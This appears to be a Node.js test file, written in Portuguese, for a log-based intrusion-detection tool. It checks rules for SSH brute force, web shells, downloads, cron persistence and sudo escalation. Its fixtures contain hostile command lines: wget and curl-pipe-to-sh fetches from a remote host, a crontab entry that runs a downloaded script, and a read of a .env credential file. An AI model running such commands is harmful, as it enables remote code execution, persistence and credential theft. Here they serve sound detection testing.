import test from 'node:test';
import assert from 'node:assert/strict';
import { fileURLToPath } from 'node:url';
import { mkdtemp, rm } from 'node:fs/promises';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { execFileSync } from 'node:child_process';

import { loadRules, compileRule, createGuard } from '../src/security/guard.js';
import * as an from '../src/pipeline/analysis.js';

const SAMPLE = fileURLToPath(new URL('../../samples/ssh-bruteforce.log', import.meta.url));
const GERADOR = fileURLToPath(new URL('../scripts/gerar-cenario.mjs', import.meta.url));

const ev = (ms, fields) => ({ ts_ms: ms, ts: new Date(ms).toISOString(), raw_ref: { file: 't.log', line_no: ms }, level: 'warning', mitre: [], ...fields });

test('todas as regras YAML carregam, com id unico e tecnica ATT&CK ou categoria operacional', () => {
  const rules = loadRules();
  assert.ok(rules.length >= 15);
  assert.equal(new Set(rules.map((r) => r.id)).size, rules.length);
  for (const r of rules) assert.ok(r.mitre.length || r.category === 'operacional', `${r.id} sem tecnica`);
});

test('regra invalida falha com mensagem que aponta o problema', () => {
  assert.throws(() => compileRule({ id: 'x', title: 'x', level: 'urgente', detection: { a: { event_type: 'y' } } }, 'x.yml'), /level "urgente" invalido/);
  assert.throws(() => compileRule({ id: 'x', title: 'x', level: 'low', detection: { a: { event_type: 'y' }, condition: 'a and b' } }, 'x.yml'), /"b", que nao e uma selecao/);
  assert.throws(() => compileRule({ id: 'x', title: 'x', level: 'low', detection: { a: { 'campo|inventado': 1 } } }, 'x.yml'), /modificador desconhecido/);
  assert.throws(() => compileRule({ id: 'x', title: 'x', level: 'low', detection: { a: { event_type: 'y' } }, correlation: { type: 'event_count', timespan: '10 minutos' } }, 'x.yml'), /timespan invalido/);
});

test('limiar de contagem: 4 varreduras nao alertam, a quinta alerta', () => {
  const rule = loadRules().find((r) => r.id === 'web-varredura');
  const g = createGuard([rule]);
  const t = Date.UTC(2026, 10, 27, 4, 0, 0);
  for (let i = 0; i < 4; i++) g.feed(ev(t + i * 1000, { event_type: 'web.scan', src_ip: '203.0.113.9', http: { path: '/.env', status: 404 } }));
  assert.equal(g.end().alerts.length, 0);
  const g2 = createGuard([rule]);
  for (let i = 0; i < 5; i++) g2.feed(ev(t + i * 1000, { event_type: 'web.scan', src_ip: '203.0.113.9', http: { path: '/.env', status: 404 } }));
  const { alerts } = g2.end();
  assert.equal(alerts.length, 1);
  assert.equal(alerts[0].count, 5);
});

test('sequencia exige ordem: login ANTES das falhas nao vira forca bruta com acesso', () => {
  const rule = loadRules().find((r) => r.id === 'ssh-forca-bruta-com-acesso');
  const t = Date.UTC(2026, 10, 27, 4, 0, 0);
  const ok = ev(t, { event_type: 'auth.ssh.accepted', src_ip: '203.0.113.9', user: 'deploy', host: 'h' });
  const fails = Array.from({ length: 10 }, (_, i) => ev(t + (i + 1) * 1000, { event_type: 'auth.ssh.failed', src_ip: '203.0.113.9', user: 'root', host: 'h' }));
  const antes = createGuard([rule]);
  [ok, ...fails].forEach((e) => antes.feed(e));
  assert.equal(antes.end().alerts.length, 0);
  const depois = createGuard([rule]);
  [...fails, { ...ok, ts_ms: t + 20_000, ts: new Date(t + 20_000).toISOString() }].forEach((e) => depois.feed(e));
  const { alerts } = depois.end();
  assert.equal(alerts.length, 1);
  assert.equal(alerts[0].severity, 'critica');
});

test('amostra: a Guarda abre um caso com a cadeia do ataque em ordem', async () => {
  const a = an.create({ name: 'guarda' });
  await an.addServerFile(a, SAMPLE);
  await an.run(a);
  const o = an.overview(a);
  const regras = new Set(o.alerts.map((al) => al.rule_id));
  for (const r of ['ssh-forca-bruta-com-acesso', 'ferramenta-baixada', 'conta-uid0', 'adulteracao-de-log']) assert.ok(regras.has(r), `regra ${r} nao disparou`);
  assert.equal(o.cases.length, 1);
  const c = o.cases[0];
  assert.equal(c.severity, 'critica');
  assert.deepEqual(c.stages, ['acesso_inicial', 'execucao', 'descoberta', 'escalada', 'evasao']);
  assert.deepEqual(c.entities.ips, ['203.0.113.47']);
  assert.deepEqual(c.entities.users.sort(), ['deploy', 'sysupd']);
  // o alerta de forca bruta cita o login aceito como evidencia
  const fb = o.alerts.find((al) => al.rule_id === 'ssh-forca-bruta-com-acesso');
  assert.ok(fb.evidence.some((id) => o.events[id].type === 'auth.ssh.accepted'));
  assert.ok(a.context.known_sources.includes('casos'));
  await an.remove(a.id);
});

test('cenario completo (versao rapida): ataque, porta dos fundos e ruido separados', async () => {
  const dir = await mkdtemp(join(tmpdir(), 'sentinela-cenario-'));
  execFileSync(process.execPath, [GERADOR, dir, '--pequeno'], { stdio: 'ignore' });
  const a = an.create({ name: 'cenario' });
  await an.addServerFile(a, join(dir, 'auth.log'));
  await an.addServerFile(a, join(dir, 'access.log'));
  await an.run(a);
  const o = an.overview(a);

  assert.equal(o.assessment.verdict, 'incidente_confirmado');
  assert.equal(o.cases.length, 1, 'o ruido nao pode abrir caso');
  const c = o.cases[0];
  assert.deepEqual(c.entities.ips.sort(), ['198.51.100.77', '203.0.113.47']);
  assert.deepEqual(c.stages, ['reconhecimento', 'acesso_inicial', 'execucao', 'descoberta', 'escalada', 'persistencia', 'evasao']);
  const noCaso = new Set(c.alerts.map((id) => o.alerts.find((al) => al.id === id).rule_id));
  for (const r of ['prompt-injection', 'conta-criada-usada', 'ssh-forca-bruta-com-acesso']) assert.ok(noCaso.has(r), `${r} fora do caso`);
  // a rajada de 502 do deploy e operacional e fica fora do caso
  const rajada = o.alerts.find((al) => al.rule_id === 'web-rajada-5xx');
  assert.ok(rajada && !rajada.case_id);
  // quem usou a porta dos fundos nao errou senha nenhuma: a Guarda o promove
  const back = o.actors.find((x) => x.ip === '198.51.100.77');
  assert.equal(back.role, 'invasor');
  assert.equal(back.role_by_rule, 'legitimo');
  assert.ok(o.background.crawler.actors > 0);
  assert.equal(o.injections.length, 1);

  await an.remove(a.id);
  await rm(dir, { recursive: true, force: true });
});

test('alertas sem IP nem conta em comum viram um caso pelo servidor externo citado nos comandos', () => {
  const rules = loadRules().filter((r) => ['web-shell', 'ferramenta-baixada'].includes(r.id));
  const g = createGuard(rules);
  const t = Date.UTC(2026, 10, 24, 13, 0, 0);
  g.feed(ev(t, { event_type: 'web.webshell', src_ip: '203.0.113.88', cmd: 'wget http://198.51.100.9/k.sh -O /tmp/.k.sh', via: 'webshell', attack: ['webshell'], http: { path: '/up/a.php?cmd=x', status: 200 } }));
  g.feed(ev(t + 600_000, { event_type: 'exec.download', host: 'portal-01', user: 'www-data', via: 'cron', cmd: 'curl -fsS http://198.51.100.9/k.sh | sh' }));
  const { alerts, cases } = g.end();
  assert.equal(alerts.length, 2);
  assert.equal(cases.length, 1);
  assert.deepEqual(cases[0].entities.iocs, ['198.51.100.9']);
  assert.equal(cases[0].title, 'Invasão pelo site (web shell)');
});

test('evidencia do alerta guarda o passo novo do meio, nao so o comeco e o fim', () => {
  const rule = loadRules().find((r) => r.id === 'web-shell');
  const g = createGuard([rule]);
  const t = Date.UTC(2026, 10, 24, 13, 0, 0);
  const cmds = ['id', 'uname -a', 'ls', 'wget http://198.51.100.9/k.sh -O /tmp/.k.sh', 'ls /tmp', 'pwd', 'ls -la', 'whoami'];
  cmds.forEach((cmd, i) => {
    const dl = cmd.startsWith('wget');
    g.feed(ev(t + i * 10_000, { event_type: 'web.webshell', src_ip: '203.0.113.88', cmd, via: 'webshell', cmd_type: dl ? 'exec.download' : null, stage: dl ? 'execucao' : 'persistencia', attack: ['webshell'], http: { path: '/up/a.php', status: 200 } }));
  });
  const [al] = g.end().alerts;
  assert.equal(al.count, cmds.length);
  assert.ok(al.evidence.some((e) => e.cmd?.startsWith('wget')), 'o download do meio sumiu da evidencia');
  assert.ok(al.stages.includes('execucao'));
});

test('cenario "invasao pelo site": upload, web shell, cron e exfiltracao num caso so; ruido e pane fora', async () => {
  const dir = await mkdtemp(join(tmpdir(), 'sentinela-portal-'));
  execFileSync(process.execPath, [GERADOR, dir, '--web'], { stdio: 'ignore' });
  const a = an.create({ name: 'portal' });
  for (const f of ['access.log', 'auth.log', 'syslog']) await an.addServerFile(a, join(dir, f));
  await an.run(a);
  const o = an.overview(a);

  assert.equal(o.assessment.verdict, 'incidente_confirmado');
  assert.equal(o.cases.length, 1, 'o ruido nao pode abrir caso');
  const c = o.cases[0];
  assert.equal(c.title, 'Invasão pelo site (upload de web shell)');
  assert.deepEqual(c.entities.ips.sort(), ['198.51.100.140', '203.0.113.88']);
  assert.deepEqual(c.entities.users, ['www-data']);
  assert.deepEqual(c.entities.iocs, ['198.51.100.9']);
  assert.deepEqual(c.stages, ['reconhecimento', 'acesso_inicial', 'execucao', 'descoberta', 'escalada', 'persistencia', 'evasao', 'exfiltracao']);
  const noCaso = new Set(c.alerts.map((id) => o.alerts.find((al) => al.id === id).rule_id));
  for (const r of ['web-upload-executado', 'web-shell', 'ferramenta-baixada', 'sudo-negado', 'web-exfiltracao', 'prompt-injection']) assert.ok(noCaso.has(r), `${r} fora do caso`);
  // a pane do PHP-FPM e operacional e fica fora do caso
  const rajada = o.alerts.find((al) => al.rule_id === 'web-rajada-5xx');
  assert.ok(rajada && !rajada.case_id);
  // quem reaproveitou o web shell de outro IP e promovido a invasor
  assert.equal(o.actors.find((x) => x.ip === '198.51.100.140').role, 'invasor');
  assert.equal(o.injections[0].field, 'referer');

  // o relatorio por regras conta a historia web (nao a do SSH) e passa na auditoria
  const { buildRuleReport } = await import('../src/report/deterministic.js');
  const { auditReport } = await import('../src/ai/report-quality.js');
  const { markdown } = buildRuleReport(a.context);
  const q = auditReport(markdown, a.context);
  assert.equal(q.grade, 'aprovado', [...q.errors, ...q.warnings].join('; '));
  assert.match(markdown, /Causa \/ falha\*\* — envio de arquivo sem validação/);
  assert.match(markdown, /seguia ativo no fim do lote/);
  assert.match(markdown, /LGPD, art\. 48/);
  assert.doesNotMatch(markdown, /força bruta de senha no SSH/);

  await an.remove(a.id);
  await rm(dir, { recursive: true, force: true });
});

test('revisao: web shell que respondeu 404 e sonda — nao conta como comando, credencial lida nem cron', () => {
  const rules = loadRules().filter((r) => ['web-shell', 'credenciais-lidas', 'agendamento-malicioso'].includes(r.id));
  const g = createGuard(rules);
  const t = Date.UTC(2026, 10, 24, 13, 0, 0);
  const hit = (ms, status, cmd, cmd_type) => ev(ms, { event_type: 'web.webshell', src_ip: '203.0.113.88', cmd, cmd_type, via: 'webshell', attack: ['webshell'], http: { method: 'GET', path: '/x.php?cmd=1', status, bytes: 100 } });
  g.feed(hit(t, 404, 'cat /var/www/.env', 'cred.file_read'));
  g.feed(hit(t + 1000, 404, '(crontab -l; echo "* * * * * curl http://198.51.100.9/k | sh") | crontab -', 'persistence.cron'));
  assert.equal(g.end().alerts.length, 0);
  const g2 = createGuard(rules);
  g2.feed(hit(t, 200, 'cat /var/www/.env', 'cred.file_read'));
  g2.feed(hit(t + 1000, 200, '(crontab -l; echo "* * * * * curl http://198.51.100.9/k | sh") | crontab -', 'persistence.cron'));
  const ids = g2.end().alerts.map((a) => a.rule_id).sort();
  assert.deepEqual(ids, ['agendamento-malicioso', 'credenciais-lidas', 'web-shell']);
});

test('revisao: conta posta no grupo sudo vira alerta alto ligado a conta criada', () => {
  const rules = loadRules().filter((r) => ['grupo-sudo'].includes(r.id));
  const g = createGuard(rules);
  const t = Date.UTC(2026, 10, 24, 13, 0, 0);
  g.feed(ev(t, { event_type: 'privesc.sudo_group', host: 'web-01', user: 'deploy', via: 'sudo', target_user: 'backup', cmd: '/usr/sbin/usermod -aG sudo backup', level: 'err' }));
  const [al] = g.end().alerts;
  assert.equal(al.severity, 'alta');
  assert.match(al.reason, /a conta backup foi colocada num grupo de administradores/);
});
